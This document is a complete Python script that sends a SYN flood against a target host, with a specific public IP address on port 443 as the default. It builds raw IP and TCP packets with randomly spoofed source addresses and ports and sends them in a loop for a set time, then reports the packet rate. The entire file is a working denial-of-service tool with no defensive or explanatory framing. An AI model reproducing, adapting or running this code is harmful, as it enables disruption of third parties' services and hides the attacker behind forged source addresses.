import socket, struct, random, time, sys
dst=sys.argv[1] if len(sys.argv)>1 else '51.222.249.133'
port=int(sys.argv[2]) if len(sys.argv)>2 else 443
dur=float(sys.argv[3]) if len(sys.argv)>3 else 10
def csum(data):
    if len(data)%2: data+=b'\x00'
    s=sum(struct.unpack('!%dH'%(len(data)//2), data))
    s=(s>>16)+(s&0xffff); s+=(s>>16)
    return (~s)&0xffff
s=socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
dsta=socket.inet_aton(dst)
end=time.time()+dur; n=0
while time.time()<end:
    srcb=struct.pack('!I', (random.getrandbits(24) | (random.randint(1,223)<<24)))
    sport=random.randint(1024,65535); seq=random.getrandbits(32)
    off_flags=(5<<12)|0x02; win=29200
    tcp=struct.pack('!HHLLHHHH', sport, port, seq, 0, off_flags, win, 0, 0)
    tc=csum(srcb+dsta+struct.pack('!BBH',0,6,len(tcp))+tcp)
    tcp=struct.pack('!HHLLHHHH', sport, port, seq, 0, off_flags, win, tc, 0)
    tot=20+len(tcp)
    iph=struct.pack('!BBHHHBBH4s4s',0x45,0,tot,random.randint(0,65535),0x4000,64,6,0,srcb,dsta)
    iph=struct.pack('!BBHHHBBH4s4s',0x45,0,tot,random.randint(0,65535),0x4000,64,6,csum(iph),srcb,dsta)
    try: s.sendto(iph+tcp,(dst,0)); n+=1
    except Exception: pass
print('sent',n,'pps',int(n/dur))
